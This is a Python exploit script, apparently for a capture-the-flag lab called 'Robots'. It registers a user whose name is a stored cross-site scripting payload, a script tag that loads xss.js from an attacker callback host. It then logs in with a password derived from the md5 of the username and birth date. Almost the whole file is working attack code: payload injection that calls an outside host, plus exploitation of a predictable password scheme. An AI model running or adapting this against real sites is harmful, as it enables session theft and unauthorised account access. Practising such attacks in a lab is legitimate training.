#!/usr/bin/env python3
"""Register a test user that loads the callback script in the Robots lab."""

import argparse
from hashlib import md5

import requests


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--ip", required=True, help="IP assigned to the current lab")
    parser.add_argument("--callback", required=True, help="http://VPN_IP:PORT")
    args = parser.parse_args()
    callback = args.callback.rstrip("/")
    if not callback.startswith("http://"):
        parser.error("callback must start with http://")
    username = f'<script src="{callback}/xss.js"></script>'
    base = f"http://{args.ip}/harm/to/self"
    session = requests.Session()
    session.trust_env = False
    session.headers["Host"] = "robots.thm"
    register = session.post(
        f"{base}/register.php",
        data={"username": username, "date_of_birth": "01/01/2000", "submit": "Submit"},
        allow_redirects=False,
        timeout=20,
    )
    print("register", register.status_code, register.headers.get("Location", ""))
    if register.status_code != 302 and "Something went wrong" not in register.text:
        raise SystemExit("Registration did not match the expected response")

    initial_password = md5((username + "0101").encode()).hexdigest()
    login = session.post(
        f"{base}/login.php",
        data={"username": username, "password": initial_password, "submit": "Submit"},
        allow_redirects=False,
        timeout=20,
    )
    print("login", login.status_code, login.headers.get("Location", ""))
    if login.status_code != 302:
        raise SystemExit("Login with the calculated password failed")


if __name__ == "__main__":
    main()
